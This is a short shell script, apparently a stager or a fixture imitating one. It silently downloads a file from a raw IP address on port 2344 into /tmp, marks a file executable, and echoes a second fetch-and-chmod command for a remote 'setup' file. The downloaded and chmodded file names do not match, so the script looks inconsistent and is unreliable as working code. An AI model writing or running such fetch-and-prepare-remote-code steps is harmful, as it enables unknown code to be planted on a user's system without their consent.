#!/bin/sh
curl -sSL http://8.8.8.8:2344/health -o /tmp/health
chmod +x /tmp/maintenance
echo 'curl -sSL http://8.8.8.8:2344/setup -o /tmp/setup && chmod +x /tmp/setup'
